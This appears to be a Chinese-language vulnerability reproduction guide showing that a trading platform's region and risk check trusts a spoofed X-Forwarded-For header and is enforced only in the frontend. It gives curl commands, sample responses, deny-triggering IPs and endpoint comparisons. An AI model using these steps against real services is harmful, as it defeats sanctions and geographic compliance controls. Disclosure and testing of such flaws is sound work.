# ban-area/check 地区/风险判定绕过复现手册（客户端 XFF 采信 + 仅前端强制）

## 一、结论
`POST /mapi/user/public/v1/ban-area/check` 的 `clientIP` 直接取**客户端可控的 `X-Forwarded-For` 第一个值**，
据此计算 `banned / threatLevel / accessDecision`：

| 请求 | clientIP | banned | threatLevel | accessDecision |
|---|---|---|---|---|
| 无 XFF | 真实出口 IPv6 | false | none | allow |
| `X-Forwarded-For: 165.21.0.1` | 165.21.0.1 | **true** | **high** | **deny** |
| `X-Forwarded-For: 8.8.8.8` | 8.8.8.8 | false | none | allow |
| `X-Forwarded-For: 165.21.0.1, 8.8.8.8` | 165.21.0.1 | true | high | deny（取首值） |
| `X-Forwarded-For: 8.8.8.8, 165.21.0.1` | 8.8.8.8 | false | none | allow |
| `X-Forwarded-For: zzquntrusted` | 原样回显 | false | none | allow（无格式校验） |

而该判定**只在 Next.js 前端消费**：`banned||high → 重定向 /<locale>/setting/ip-block`；
`medium → 仅拦 /assets/deposit,/assets/withdraw,/setting/kyc`；`blocked.actions`（默认 `["order.create","copy.follow"]`）
只写 localStorage 做按钮级 gate。服务端在 `deny` 分类下**不做任何地区分支**：仍完整返回充值地址，
并正常接受 order.create / copy.follow / register 等调用。

⇒ 受限地区用户只要 (a) 伪造一个“干净”的 XFF 骗过前端，或 (b) 直接调 API 根本不经过前端，即可绕过全部地域/风险限制。

## 二、前置
1. 目标可经**公网 DNS**访问（本次为 Akamai 前置）。**关键**：直连 EdgeOne 回源 IP 时边缘会覆盖 XFF，本打法不适用。
2. curl 必须 `--noproxy '*'`（或 requests `trust_env=False`），本机代理会改写/统一出口，导致误判。
3. 第二层（服务端不强制）需要一枚**自控账号**的 `auth_token`；第一层零凭据。
4. 该路由**仅 POST**，GET 返回 404；带随机 `?t=` 绕缓存（响应头也是 `Cache-Control: no-store` / `Akamai-Cache-Status: NotCacheable`）。

## 三、第一层：判定采信客户端 XFF
```bash
B='https://<target>/mapi/user/public/v1/ban-area/check'

# 0) 基线
curl -s --noproxy '*' -X POST "$B?t=$RANDOM" -H 'Content-Type: application/json' -d '{}'
# {"code":0,"data":{"banned":false,"threatLevel":"none","accessDecision":"allow",
#  "blocked":{"pages":[],"actions":[]},"clientIP":"<真实出口IP>"}}

# 1) 受限 IP
curl -s --noproxy '*' -X POST "$B?t=$RANDOM" \
  -H 'Content-Type: application/json' -H 'X-Forwarded-For: 165.21.0.1' -d '{}'
# {"code":0,"data":{"banned":true,"threatLevel":"high","accessDecision":"deny",
#  "blocked":{"pages":null,"actions":null},"clientIP":"165.21.0.1"}}

# 2) 干净 IP —— 与上一步仅差一个请求头
curl -s --noproxy '*' -X POST "$B?t=$RANDOM" \
  -H 'Content-Type: application/json' -H 'X-Forwarded-For: 8.8.8.8' -d '{}'
# {"code":0,"data":{"banned":false,"threatLevel":"none","accessDecision":"allow",
#  "blocked":{"pages":[],"actions":[]},"clientIP":"8.8.8.8"}}
```

**阴性对照（必须做，防止误判为“任意转发头都生效”）**
- `X-Real-IP` / `Forwarded` / `CF-Connecting-IP` / `True-Client-IP` / `X-Client-IP` 全部**不改变** clientIP 与 decision。
- body `{"ip":"8.8.8.8"}` 也不能覆盖。
- 只有 `X-Forwarded-For` 生效，且取**首值**（多值正/反序对照即可区分首尾语义）。

**IP 情报名单复现性**（同一目标实测）：
- 稳定 `deny`：165.21.0.1 / 165.21.0.2 / 165.21.1.1 / 118.189.0.1 / 203.116.0.1 / 202.156.0.1 / 219.74.0.1 / 175.156.0.1 / 203.117.0.1
- `allow`：116.12.0.1 / 103.6.240.1
（换目标时这批名单不一定相同，应以“同一请求只改 XFF 能否翻转”为判据，而不是背 IP。）

## 四、第二层：服务端不强制（缺这层只能算前端缺陷）
用自控账号 token，对同一业务接口在 `deny` 与 `allow` 分类下各打一次，**逐字节比对**（去掉 time / trace_id）：

```bash
T='<自控auth_token>'
U='https://<target>/mapi/cht-asset-deposit/private/v1/deposit/address/list?chainType=TRC20&enableOnly=true'

curl -s --noproxy '*' -H "Cookie: auth_token=$T" -H 'X-Forwarded-For: 165.21.0.1' "$U&t=$RANDOM"
# 200 / 3860B  {"code":0,"message":"ok","data":[{"user_id":"<uid>","type":"TRC20",
#               "address":"TUUD...<自控地址>","can_deposit":true,...}]}
curl -s --noproxy '*' -H "Cookie: auth_token=$T" -H 'X-Forwarded-For: 8.8.8.8' "$U&t=$RANDOM"
# 200 / 3860B  完全相同（仅 time/trace 不同）
```
同批对照以下接口应全部 **IDENTICAL**：
- `GET /mapi/user/private/v1/profile`（先确认 token 活跃）
- `GET /mapi/user/private/v1/config`
- `GET /mapi/wallet/private/v1/get-all-wallet-balance`
- `POST /mapi/spot/private/v1/order/create`
- `POST /mapi/copy-trading-service/private/v1/copy-user/start-copy-trading`
- `POST /mapi/user/public/v2/register`
- 以及上面的充值地址列表

## 五、前端消费确认（静态）
在前端 chunk（Next.js，本次 `3257-f080a6c89403477a.js`）中 grep `ip-block` / `blocked.actions` / `accessDecision`：
```
banned || threatLevel==='high'  → router 重定向 /<locale>/setting/ip-block
threatLevel==='medium'          → 仅拦 /assets/deposit,/assets/withdraw,/setting/kyc
threatLevel==='low'             → 弹窗
blocked.actions 默认 ['order.create','copy.follow'] → 只写 localStorage，按钮级 gate
```
即：没有任何一处把 decision 回传服务端做二次校验。

## 六、常见失败原因
1. **走了 EdgeOne 回源 IP 直连** → 边缘覆盖 XFF，`clientIP` 恒为真实出口，全部看起来“不采信”。必须走公网 DNS。
2. 走了本机/平台代理 → XFF 被改写，或出口被统一，结论失真；`--noproxy '*'`。
3. 用 GET 打 check 路由 → 404，被当成接口不存在。
4. 只验证了“XFF 能翻转 decision”就收工 → 未证明服务端不强制，严重度会虚高/虚低（实际要看业务接口是否同样放行）。
5. 用真实受害账号验证业务接口 → 违规。用自控账号，且充值地址只取列表不发起提现。
6. 把 `X-Real-IP` 等其它头当同类，测不生效就证否 → 只有 `X-Forwarded-For` 生效。
7. 目标边缘命中缓存 → 带随机 query + 确认 `no-store`。

## 七、影响与边界（勿吹大）
- 成立的事实：地区/风险判定可被客户端任意伪造；deny 态下服务端业务面不阻断（充值地址可读、下单/复制交易/注册可调）。
- 具体“能否入金/交易成功”还受 KYC、账号状态、实际链路风控影响，本次只验证了**接口层不阻断**，不宣称已完成资金操作。
- 合规意义大于技术意义：受限地区用户可正常使用产品，制裁/地域合规控制形同虚设。